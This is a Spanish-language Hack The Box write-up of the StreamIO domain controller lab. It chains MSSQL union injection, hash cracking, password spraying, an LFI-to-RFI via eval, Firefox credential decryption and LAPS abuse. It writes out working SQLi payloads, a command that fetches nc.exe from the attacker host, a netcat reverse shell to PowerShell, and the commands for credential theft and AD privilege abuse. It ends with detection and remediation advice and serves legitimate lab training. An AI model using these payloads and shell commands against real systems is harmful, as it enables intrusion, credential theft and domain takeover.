---
title: "HTB — StreamIO"
date: 2026-12-18 11:30:00 -0500
categories: [Writeups, HTB]
tags: [htb, windows, active-directory, web, sqli, mssql, hashcat, hydra, lfi, rfi, php, firefox, firepwd, bloodhound, bloodyad, laps]
logo: logo.png
image:
  path: banner.png
  alt: "StreamIO — Hack The Box"
description: "Una SQL injection en el buscador de películas nos da hashes MD5, un parámetro oculto del panel de administración abre un LFI que acaba en RFI por un eval, y las contraseñas que Firefox guardaba nos llevan a un usuario que puede leer la contraseña LAPS del DC."
---

## Resumen

| Campo | Valor |
| --- | --- |
| Plataforma | Hack The Box |
| SO | Windows Server 2019 (controlador de dominio) |
| Dificultad | Media |
| IP | `<IP_STREAMIO>` |
| Técnicas | SQLi UNION en MSSQL · Crackeo MD5 con hashcat · Spray web con hydra · Fuzzing de parámetros · LFI con `php://filter` · RFI por `eval(file_get_contents())` · Backup de base de datos · Contraseñas de Firefox (firepwd) · WriteOwner sobre grupo · ReadLAPSPassword |

StreamIO es un controlador de dominio que además sirve una web de streaming en IIS con PHP. El certificado del 443 delata dos nombres: **streamio.htb** y **watch.streamio.htb**. En el subdominio, el buscador de películas (`search.php`) es vulnerable a **SQL injection** sobre **MSSQL**, con un WAF sencillo que manda a `blocked.php` ciertas palabras. Con un `UNION` sacamos la tabla `users`, con contraseñas en **MD5** que crackean casi a la mitad.

Ninguna vale en el dominio, pero una entra en el login de **streamio.htb**. El panel `/admin/` tiene un parámetro oculto, `debug`, que hace `include` de lo que le pasemos. Con `php://filter` leemos el código: `index.php` guarda las credenciales de SQL de `db_admin`, y `master.php` termina con un `eval(file_get_contents($_POST['include']))`, es decir, ejecuta el PHP de cualquier URL que le mandemos. Eso nos da una shell como `yoshihide`.

Desde dentro, con `db_admin` encontramos la base **streamio_backup**, que conserva el hash de `nikk37`, un usuario del dominio con WinRM. En su perfil de **Firefox** hay contraseñas guardadas; una de ellas es la de **JDgodd**, que es dueño del grupo **Core Staff**, y ese grupo puede leer la contraseña **LAPS** del DC. Nos metemos en el grupo, leemos LAPS y entramos como `Administrator`.

> [!note] Cadena de ataque
> nmap → cert del 443: streamio.htb + watch.streamio.htb → gobuster (feroxbuster falla con el TLS) → `search.php` SQLi UNION MSSQL (6 columnas) → `sysobjects`/`syscolumns` → `users` con MD5 → hashcat → hydra contra `login.php` → yoshihide (web) → ffuf en `/admin/` → parámetro `debug` (include) → `php://filter` → `index.php` (creds `db_admin`) + `master.php` (`eval`) → RFI → nc.exe → shell yoshihide → sqlcmd `streamio_backup` → MD5 de nikk37 → evil-winrm (user) → Firefox `key4.db` + `logins.json` → firepwd → spray → JDgodd → BloodHound: Owns Core Staff → ReadLAPSPassword sobre DC → bloodyAD → `nxc ldap -M laps` → evil-winrm Administrator (root).

## Reconocimiento

```bash
sudo nmap -p- -Pn --min-rate 1000 <IP_STREAMIO> -oN ports.txt
```

```text
PORT      STATE SERVICE
53/tcp    open  domain
80/tcp    open  http
88/tcp    open  kerberos-sec
135/tcp   open  msrpc
139/tcp   open  netbios-ssn
389/tcp   open  ldap
443/tcp   open  https
445/tcp   open  microsoft-ds
464/tcp   open  kpasswd5
593/tcp   open  http-rpc-epmap
636/tcp   open  ldapssl
3268/tcp  open  globalcatLDAP
3269/tcp  open  globalcatLDAPssl
5985/tcp  open  wsman
9389/tcp  open  adws
...
```

Un DC con web en el **80** y el **443**. Lo primero en un HTTPS es mirar el certificado, que suele regalar nombres:

```bash
sudo nmap -p 443 -sCV <IP_STREAMIO>
```

```text
443/tcp open  ssl/http Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_ssl-date: ...; +7h00m00s from scanner time.
| ssl-cert: Subject: commonName=streamIO/countryName=EU
| Subject Alternative Name: DNS:streamIO.htb, DNS:watch.streamIO.htb
```

Dos sitios. También apuntamos el desfase de reloj (+7h) por si luego toca Kerberos.

```bash
echo "<IP_STREAMIO> streamIO.htb watch.streamIO.htb dc.streamIO.htb" | sudo tee -a /etc/hosts
```

## Enumeración web

### feroxbuster no conecta, gobuster sí

```bash
feroxbuster -u https://watch.streamio.htb -k -x php -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt
```

```text
Could not connect to https://watch.streamio.htb/, skipping...
ERROR: Could not connect to any target provided
```

El `/etc/hosts` estaba bien y `curl -k -I` respondía (`Microsoft-IIS/10.0`, `PHP/7.2.26`), así que el problema era de feroxbuster con el TLS antiguo del servidor. Con gobuster no hay drama:

```bash
gobuster dir -u https://watch.streamio.htb -k -x php -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt -t 50
```

```text
/static               (Status: 301) [Size: 157] [--> https://watch.streamio.htb/static/]
/index.php            (Status: 200) [Size: 2829]
/search.php           (Status: 200) [Size: 253887]
/blocked.php          (Status: 200) [Size: 677]
```

> [!tip] Si una herramienta falla, prueba otra antes de dudar del objetivo
> Comprueba primero con `curl -k -I` que el sitio responde. Si responde, el problema es la herramienta (aquí, TLS viejo), no el host.

`search.php` es un buscador de películas, y `blocked.php` huele a filtro tipo WAF que salta con ciertas palabras.

## SQL injection en search.php

Tres búsquedas para confirmar la inyección:

```text
man
man'
man';-- -
```

La tercera devuelve lo mismo que la primera: la comilla cierra la cadena y el comentario anula el resto. La consulta es del tipo `... LIKE '%texto%'` y, al ser IIS en Windows, el motor es **MSSQL**. Palabras como `OR` o `sleep` mandan a `blocked.php`, pero `UNION` pasa.

### Número de columnas

Subiendo el número de columnas hasta que la página pinta algo:

```text
abcd' union select 1,2,3,4,5,6-- -
```

**Seis columnas**, y la **2** es la que se ve en la página.

### Tablas y columnas

En MSSQL, las tablas de usuario están en `sysobjects` con `xtype='U'`:

```text
abcd' union select 1,name,3,4,5,6 from sysobjects where xtype='U'-- -
```

Sale una tabla `users`. Sus columnas, con `syscolumns`:

```text
abcd' union select 1,name,3,4,5,6 from syscolumns where id=(select id from sysobjects where name='users')-- -
```

`username` y `password`. Las juntamos en la columna visible:

```text
abcd' union select 1,concat(username,':',password),3,4,5,6 from users-- -
```

```text
admin :<md5>
Alexendra :<md5>
Austin :<md5>
...
yoshihide :<md5>
```

30 usuarios con hashes **MD5**. Ojo con los espacios: la columna `username` es de ancho fijo y deja espacios antes de los dos puntos. Hay que limpiarlos antes de pasárselos a hashcat:

```bash
grep ':' raw.txt | sed 's/ *:/:/' > hashes.txt
```

### Crackeo

```bash
hashcat -m 0 --username hashes.txt /usr/share/wordlists/rockyou.txt
hashcat -m 0 --username hashes.txt --show > cracked.txt
```

Caen **12** de 30 (`admin`, `Barry`, `Bruno`, `Clara`, `Juliette`, `Lauren`, `Lenord`, `Michelle`, `Sabrina`, `Thane`, `Victoria` y `yoshihide`).

> [!warning] No encadenes `--show` con `||`
> `hashcat ... --show || hashcat ...` parece cómodo, pero si `--show` no encuentra nada termina igual con éxito y el crackeo nunca arranca. Dos comandos separados.

## Acceso al panel de administración

### Dominio vs web

Primero lo barato: ¿alguna vale en el dominio?

```bash
cut -d: -f1 cracked.txt > users.txt
cut -d: -f3 cracked.txt > pass.txt
nxc smb <IP_STREAMIO> -u users.txt -p pass.txt --no-bruteforce --continue-on-success
```

Todas `STATUS_LOGON_FAILURE`. Pero **streamio.htb** tiene su propio login, así que probamos ahí:

```bash
hydra -L users.txt -P pass.txt streamio.htb https-post-form "/login.php:username=^USER^&password=^PASS^:F=failed"
```

```text
[443][http-post-form] host: streamio.htb   login: yoshihide   password: <PASS_YOSHIHIDE>
```

`yoshihide` entra en la web, y con su sesión se abre `https://streamio.htb/admin/`.

### El parámetro oculto `debug`

El panel funciona con parámetros en la URL: `?user=`, `?staff=`, `?movie=`, `?message=`. Con la cookie de sesión, buscamos alguno que no esté en el menú:

```bash
ffuf -u 'https://streamio.htb/admin/?FUZZ=' -w /usr/share/seclists/Discovery/Web-Content/burp-parameter-names.txt -b 'PHPSESSID=<COOKIE>' -fs 1678
```

```text
debug                   [Status: 200, Size: 1712, Words: 90, Lines: 50]
movie                   [Status: 200, Size: 320235, Words: 15986, Lines: 10791]
staff                   [Status: 200, Size: 12484, Words: 1784, Lines: 399]
user                    [Status: 200, Size: 2073, Words: 146, Lines: 63]
```

**debug** responde con `this option is for developers only` y hace `include` de lo que recibe. Si le pasamos un `.php` lo ejecuta, así que para **leer** el código usamos el filtro de base64 de PHP:

```text
https://streamio.htb/admin/?debug=php://filter/convert.base64-encode/resource=index.php
```

```bash
echo '<BASE64>' | base64 -d
```

Dos cosas importantes en `index.php`. Las credenciales de la base de datos:

```php
$connection = array("Database"=>"STREAMIO", "UID" => "db_admin", "PWD" => '<PASS_DB_ADMIN>');
$handle = sqlsrv_connect('(local)',$connection);
```

Y el `include` sin filtro (solo bloquea `index.php` para no entrar en bucle):

```php
if(isset($_GET['debug']))
{
    echo 'this option is for developers only';
    if($_GET['debug'] === "index.php") {
        die(' ---- ERROR ---- ');
    } else {
        include $_GET['debug'];
    }
}
```

### master.php: de LFI a RFI

En `/admin/` hay más archivos que los del menú:

```bash
gobuster dir -u https://streamio.htb/admin/ -k -x php -w /usr/share/seclists/Discovery/Web-Content/raft-medium-files.txt -c 'PHPSESSID=<COOKIE>'
```

```text
/index.php            (Status: 200) [Size: 1678]
/master.php           (Status: 200) [Size: 58]
```

`master.php` solo funciona incluido (`Only accessible through includes`). Lo leemos igual y al final aparece la joya:

```php
<form method="POST">
<input name="include" hidden>
</form>
<?php
if(isset($_POST['include']))
{
if($_POST['include'] !== "index.php" )
eval(file_get_contents($_POST['include']));
else
echo(" ---- ERROR ---- ");
}
?>
```

`file_get_contents()` acepta URLs, y lo que devuelva pasa por `eval()`. Si incluimos `master.php` con `debug` y le mandamos por POST una URL nuestra, **ejecuta el PHP que sirvamos**.

## Shell como yoshihide

El código va a `eval()`, así que **no lleva** `<?php`:

```bash
cp /usr/share/windows-resources/binaries/nc.exe .
echo 'system($_GET["c"]);' > rce.php
python3 -m http.server 8000
```

En otra terminal, `nc -lvnp 4444` (el Pwnbox no traía `rlwrap`). Primero subimos nc.exe y luego lo lanzamos:

```bash
curl -k -b 'PHPSESSID=<COOKIE>' 'https://streamio.htb/admin/?debug=master.php&c=curl+<IP_ATACANTE>:8000/nc.exe+-o+C:\Windows\Temp\nc.exe' -d 'include=http://<IP_ATACANTE>:8000/rce.php'
curl -k -b 'PHPSESSID=<COOKIE>' 'https://streamio.htb/admin/?debug=master.php&c=C:\Windows\Temp\nc.exe+<IP_ATACANTE>+4444+-e+powershell' -d 'include=http://<IP_ATACANTE>:8000/rce.php'
```

```text
PS C:\inetpub\streamio.htb\admin> whoami
streamio\yoshihide
```

## Movimiento lateral: el backup de la base de datos

`yoshihide` no tiene nada interesante en su perfil, pero ya tenemos las credenciales de `db_admin`. ¿Qué bases de datos hay?

```powershell
sqlcmd -S localhost -U db_admin -P '<PASS_DB_ADMIN>' -Q "select name from sys.databases"
```

Además de `STREAMIO` aparece **streamio_backup**, que desde la web no veíamos. Sus usuarios:

```powershell
sqlcmd -S localhost -U db_admin -P '<PASS_DB_ADMIN>' -d streamio_backup -Q "select username,password from users"
```

```text
nikk37         <md5>
yoshihide      <md5>
James          <md5>
Theodore       <md5>
...
```

Y los usuarios del dominio para cruzar:

```powershell
net user /domain
```

```text
Administrator            Guest                    JDgodd
krbtgt                   Martin                   nikk37
yoshihide
```

**nikk37** está en el dominio y su hash solo aparece en el backup. Lo crackeamos en la máquina atacante:

```bash
echo 'nikk37:<md5>' > nikk.txt
hashcat -m 0 --username nikk.txt /usr/share/wordlists/rockyou.txt
hashcat -m 0 --username nikk.txt --show
```

Y tiene WinRM:

```bash
evil-winrm -i <IP_STREAMIO> -u nikk37 -p '<PASS_NIKK37>'
```

El `user.txt` está en su escritorio.

## Escalada

### Contraseñas guardadas en Firefox

"Think dumber": ¿qué programa de usuario guarda contraseñas? El navegador. `nikk37` tiene perfil de Firefox:

```powershell
dir C:\Users\nikk37\AppData\Roaming\Mozilla\Firefox\Profiles\
```

```text
d-----        2/22/2022   2:40 AM                5rwivk2l.default
d-----        2/22/2022   2:42 AM                br53rxeg.default-release
```

El que tiene datos es `default-release`. Nos bajamos los dos archivos que necesita el descifrado: `key4.db` (la clave) y `logins.json` (las credenciales cifradas).

```powershell
cd C:\Users\nikk37\AppData\Roaming\Mozilla\Firefox\Profiles\br53rxeg.default-release
download key4.db
download logins.json
```

> [!warning] `download` va solo en su línea
> Si pegas varios comandos a la vez en evil-winrm, `download` llega a PowerShell como si fuera un cmdlet y falla con *The term 'download' is not recognized*. Uno por uno.

Sin contraseña maestra, **firepwd** los descifra directamente:

```bash
git clone https://github.com/lclevy/firepwd ~/firepwd
pip3 install --user pycryptodome pyasn1
python3 ~/firepwd/firepwd.py
```

```text
password check? True
decrypting login/password pairs
https://slack.streamio.htb:b'admin',b'<PASS_FF_1>'
https://slack.streamio.htb:b'nikk37',b'<PASS_FF_2>'
https://slack.streamio.htb:b'yoshihide',b'<PASS_FF_3>'
https://slack.streamio.htb:b'JDgodd',b'<PASS_FF_4>'
```

Cuatro contraseñas, y las etiquetas no son de fiar (la de "admin" lleva el nombre de JDgodd dentro). Spray cruzado de todas contra todos los usuarios del dominio:

```bash
printf 'Administrator\nJDgodd\nMartin\nnikk37\nyoshihide\n' > dom_users.txt
# ff_pass.txt: las 4 contraseñas de Firefox, una por línea
nxc smb <IP_STREAMIO> -u dom_users.txt -p ff_pass.txt --continue-on-success
```

```text
SMB   <IP_STREAMIO>  445  DC  [+] streamIO.htb\JDgodd:<PASS_JDGODD>
```

La contraseña que Firefox guardaba como `admin` es la de **JDgodd** en el dominio.

### BloodHound: JDgodd → Core Staff → LAPS

JDgodd no tiene WinRM, así que toca ver qué puede hacer en AD:

```bash
bloodhound-python -u JDgodd -p '<PASS_JDGODD>' -d streamio.htb -ns <IP_STREAMIO> -c all --zip
```

En *Outbound Object Control* de JDgodd aparece el camino:

- **JDgodd** tiene **Owns / WriteOwner** sobre el grupo **Core Staff**.
- **Core Staff** tiene **ReadLAPSPassword** sobre el equipo **DC**.

LAPS rota la contraseña del administrador local de cada equipo y la guarda en un atributo del objeto equipo (`ms-Mcs-AdmPwd`); quien tenga permiso de lectura sobre ese atributo la ve en claro. Y en un DC, el "administrador local" es el `Administrator` del dominio.

Como dueños del grupo, primero nos damos control total sobre él y luego nos añadimos:

```bash
bloodyAD --host <IP_STREAMIO> -d streamio.htb -u JDgodd -p '<PASS_JDGODD>' add genericAll 'Core Staff' JDgodd
bloodyAD --host <IP_STREAMIO> -d streamio.htb -u JDgodd -p '<PASS_JDGODD>' add groupMember 'Core Staff' JDgodd
```

### Lectura de LAPS

```bash
nxc ldap <IP_STREAMIO> -u JDgodd -p '<PASS_JDGODD>' -M laps
```

```text
LAPS   <IP_STREAMIO>  389  DC  [*] Getting LAPS Passwords
LAPS   <IP_STREAMIO>  389  DC  Computer:DC$ User:                Password:<PASS_LAPS>
```

```bash
evil-winrm -i <IP_STREAMIO> -u Administrator -p '<PASS_LAPS>'
```

El `root.txt` no está en el escritorio de `Administrator`. Lo buscamos:

```powershell
Get-ChildItem C:\Users -Recurse -Filter root.txt -ErrorAction SilentlyContinue
```

```text
    Directory: C:\Users\Martin\Desktop

-ar---       12/18/2026   3:19 PM             34 root.txt
```

En el escritorio de **Martin**. Root.

## Limpieza

- Sacar a `JDgodd` de *Core Staff* y quitarle el `genericAll` sobre el grupo (`bloodyAD ... remove groupMember 'Core Staff' JDgodd` y `remove genericAll 'Core Staff' JDgodd`).
- Borrar `C:\Windows\Temp\nc.exe`.
- La contraseña LAPS que leímos sigue siendo válida hasta la próxima rotación; en un pentest real se pide forzar la rotación (`Reset-AdmPwdPassword`).
- En la máquina atacante: `rce.php`, `nc.exe`, `key4.db`, `logins.json`, los archivos de hashes, el pot de hashcat y el zip de BloodHound.

## Lecciones aprendidas

- **Mira el certificado del 443.** Los SAN dan subdominios que no salen en ningún otro sitio.
- **Si feroxbuster no conecta, gobuster.** Antes, `curl -k -I` para descartar que el fallo sea del host.
- **SQLi en MSSQL:** `sysobjects where xtype='U'` para tablas, `syscolumns where id=(...)` para columnas, `concat()` para juntar en la columna visible. Si hay WAF, `UNION` suele pasar donde `OR` no.
- **Limpia la salida antes de crackear:** las columnas de ancho fijo dejan espacios.
- **Prueba las credenciales en todos los servicios.** Aquí no valían en el dominio pero sí en la web, y al revés con las de Firefox.
- **Parámetros ocultos:** con sesión iniciada, `ffuf` con `burp-parameter-names.txt` sobre la página del panel.
- **`include` + `php://filter/convert.base64-encode`** para leer el código en lugar de ejecutarlo. El código fuente casi siempre trae credenciales.
- **`eval(file_get_contents($_POST[...]))` es RFI:** sirve el payload sin `<?php`, porque `eval` espera código PHP sin etiquetas.
- **Los backups de base de datos guardan usuarios antiguos.** Lista siempre `sys.databases`.
- **Los navegadores guardan contraseñas.** `key4.db` + `logins.json` + firepwd. No te fíes de la etiqueta de cada entrada: haz spray cruzado.
- **WriteOwner/Owns sobre un grupo = puedes entrar en él.** Y mira qué permisos tiene ese grupo, no solo qué permisos tienes tú.
- **ReadLAPSPassword sobre un DC = Domain Admin.**
- **La flag no siempre está donde crees:** `Get-ChildItem -Recurse -Filter`.

## Cadena de ataque

```text
nmap -p- → DC + 80/443 (IIS + PHP)
  → nmap -sCV 443 → SAN: streamio.htb, watch.streamio.htb → /etc/hosts
  → feroxbuster falla (TLS) → gobuster → search.php + blocked.php (WAF)
  → search.php: man';-- - → SQLi MSSQL → UNION 6 columnas (la 2 visible)
  → sysobjects (xtype='U') → users → syscolumns → username, password
  → concat(username,':',password) → 30 MD5 → sed (espacios) → hashcat -m 0 → 12 en claro
  → nxc smb: ninguna vale en el dominio
  → hydra https-post-form /login.php → yoshihide (web)
  → /admin/ + ffuf (cookie) → parámetro oculto debug = include
  → php://filter/convert.base64-encode → index.php: db_admin + include sin filtro
  → gobuster /admin/ → master.php → eval(file_get_contents($_POST['include']))
  → ?debug=master.php + include=http://<IP_ATACANTE>:8000/rce.php → RCE
  → nc.exe → shell yoshihide
  → sqlcmd db_admin → sys.databases → streamio_backup → MD5 de nikk37
  → hashcat → evil-winrm nikk37 (user)
  → Firefox br53rxeg.default-release → key4.db + logins.json → firepwd → 4 contraseñas
  → spray cruzado → JDgodd
  → BloodHound: JDgodd Owns Core Staff → Core Staff ReadLAPSPassword DC
  → bloodyAD add genericAll + add groupMember
  → nxc ldap -M laps → contraseña de Administrator
  → evil-winrm Administrator → root.txt en el escritorio de Martin (root)
```

## Visión defensiva

- **Detección:** peticiones a `search.php` con comillas, `union`, `sysobjects` o `--` en los logs de IIS; ráfagas de logins fallidos contra `login.php`; peticiones con `php://filter` o URLs externas en parámetros; procesos `cmd`/`powershell` hijos del worker de IIS (`w3wp.exe`/`php-cgi.exe`) y conexiones salientes desde el servidor web; logins por WinRM de cuentas que no suelen usarlo; cambios en la DACL o el propietario de grupos (5136) y altas en grupos (4728/4732); lecturas del atributo `ms-Mcs-AdmPwd` (4662 con auditoría SACL).
- **Mitigación:** consultas parametrizadas en lugar de concatenar la entrada del usuario; contraseñas con hash fuerte y con sal (bcrypt/Argon2), no MD5; quitar el parámetro `debug` y no usar nunca `include`/`eval` sobre la entrada del usuario; `allow_url_include`/`allow_url_fopen` desactivados; credenciales de BD fuera del código; borrar o proteger los backups de BD que ya no se usan; no reutilizar contraseñas ni guardarlas en el navegador en servidores; revisar los propietarios de los grupos y quién puede leer LAPS.

## Remediación

| Hallazgo | Riesgo | Recomendación |
| --- | --- | --- |
| SQL injection en `search.php` (MSSQL) | Crítico | Consultas parametrizadas; el WAF por lista negra no basta |
| Contraseñas de la web en MD5 sin sal | Alto | Migrar a bcrypt o Argon2; forzar cambio de contraseñas |
| Parámetro `debug` con `include` sin filtrar (LFI) | Alto | Eliminar el parámetro de producción; lista blanca de archivos |
| `eval(file_get_contents())` sobre entrada del usuario en `master.php` (RFI/RCE) | Crítico | Eliminar el código; desactivar `allow_url_fopen` |
| Credenciales de `db_admin` en el código fuente | Alto | Guardarlas fuera del webroot o en un gestor de secretos; mínimo privilegio en la BD |
| Base `streamio_backup` con hashes de usuarios del dominio | Alto | Borrar los backups antiguos o restringir su acceso |
| Contraseñas de dominio guardadas en Firefox | Alto | Prohibir el gestor de contraseñas del navegador en servidores por GPO; rotar las contraseñas expuestas |
| JDgodd propietario de Core Staff | Alto | Cambiar el propietario del grupo a Domain Admins; revisar las ACL |
| Core Staff con ReadLAPSPassword sobre el DC | Crítico | LAPS no debería aplicarse a DC; limitar la lectura de LAPS a administradores de nivel 0 |
